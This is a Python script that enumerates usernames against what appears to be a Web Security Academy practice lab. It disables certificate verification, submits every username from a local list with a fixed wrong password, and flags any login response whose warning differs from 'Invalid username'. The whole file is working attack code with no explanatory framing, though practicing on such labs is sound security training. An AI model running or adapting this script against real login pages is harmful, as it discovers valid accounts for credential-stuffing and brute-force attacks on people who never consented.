import urllib.request, ssl, re, http.cookiejar, urllib.parse, json, sys
ctx = ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
url = 'https://0a6f0052049513ca81605cba006900e4.web-security-academy.net/'
lists = json.load(open(r'C:/Users/akunp/.cursor/projects/empty-window/trenches-playbook-bot/data/authtest_lists.json'))
users = lists['users']
start = int(sys.argv[1]); batch = int(sys.argv[2])
cj = http.cookiejar.CookieJar()
op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj), urllib.request.HTTPSHandler(context=ctx))
results = []
for u in users[start:start+batch]:
    data = urllib.parse.urlencode({'username': u, 'password': 'wrongpassword999'}).encode()
    try:
        r = op.open(url + 'login', data=data, timeout=30)
        body = r.read().decode()
    except urllib.error.HTTPError as e:
        body = e.read().decode()
    m = re.search(r'is-warning">\s*([^<]+?)\s*</p>', body)
    msg = m.group(1) if m else 'NO_WARNING'
    results.append((u, msg))
    if msg != 'Invalid username':
        print("DIFF:", u, "→", msg)
json.dump(results, open(r'C:/Users/akunp/.cursor/projects/empty-window/trenches-playbook-bot/data/authenum_msg_' + str(start) + '.json', 'w'))
print("done", start)
